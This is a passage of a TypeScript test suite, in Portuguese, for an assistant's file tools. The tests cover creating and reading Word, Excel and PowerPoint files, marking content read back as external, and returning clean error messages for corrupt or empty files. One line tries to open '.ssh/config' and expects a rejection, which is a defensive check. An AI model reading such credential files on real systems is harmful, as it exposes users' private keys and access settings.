    await expect(usar('abrir_arquivo', { caminho: por('.ssh/config') })).rejects.toThrow();
  });
});

describe('ler documentos', () => {
  const lerCom = async (args: { caminho: string }) => {
    const f = ferramentasDeArquivos(async () => undefined, lugares).find((x) => x.nome === 'ler_arquivo')!;
    return f.executar(args, { deposito, agora: () => new Date(), sinal: new AbortController().signal, origem: 'ia', pedido: '', conversa: [] } as never);
  };

  it('lê o que acabou de criar, em Word, Excel e PowerPoint, como conteúdo de fora', async () => {
    for (const [nome, texto, tem] of [
      ['carta.docx', '# Proposta\n\nPrazo de 30 dias.', ['# Proposta', 'Prazo de 30 dias.']],
      ['gastos.xlsx', '| Item | Valor |\n|--|--|\n| Luz | 120,50 |\n| Total | =SOMA(B2:B2) |', ['Luz', '120,5']],
      ['aula.pptx', '# Aula 1\n\n- Começo\n- Fim', ['Aula 1', 'Começo']],
    ] as const) {
      const c = await fazer('criar_arquivo', { caminho: nome, conteudo: texto });
      const r = await lerCom({ caminho: c.texto.match(/Criei (.+)\.$/m)?.[1] ?? nome });
      expect(r.externo, nome).toBe(true);
      for (const t of tem) expect(r.texto, nome).toContain(t);
    }
  });

  it('diz o que fazer com arquivo antigo, quebrado ou vazio', async () => {
    for (const [nome, dados] of [['velha.xls', 'x\0\u0001\u0002'], ['quebrada.docx', 'isto não é um zip'], ['vazia.xlsx', ''], ['ruim.pdf', 'nada']] as const) {
      por(`Documents/${nome}`, dados);
      const erro = await lerCom({ caminho: join(docs, nome) }).then((r) => r.texto, (e: Error) => e.message);
      expect(erro, nome).toMatch(/\p{L}{3}.*\./u);
      expect(erro, nome).not.toMatch(/undefined|TypeError|Error:|inflate|header/i);
    }
  });
});
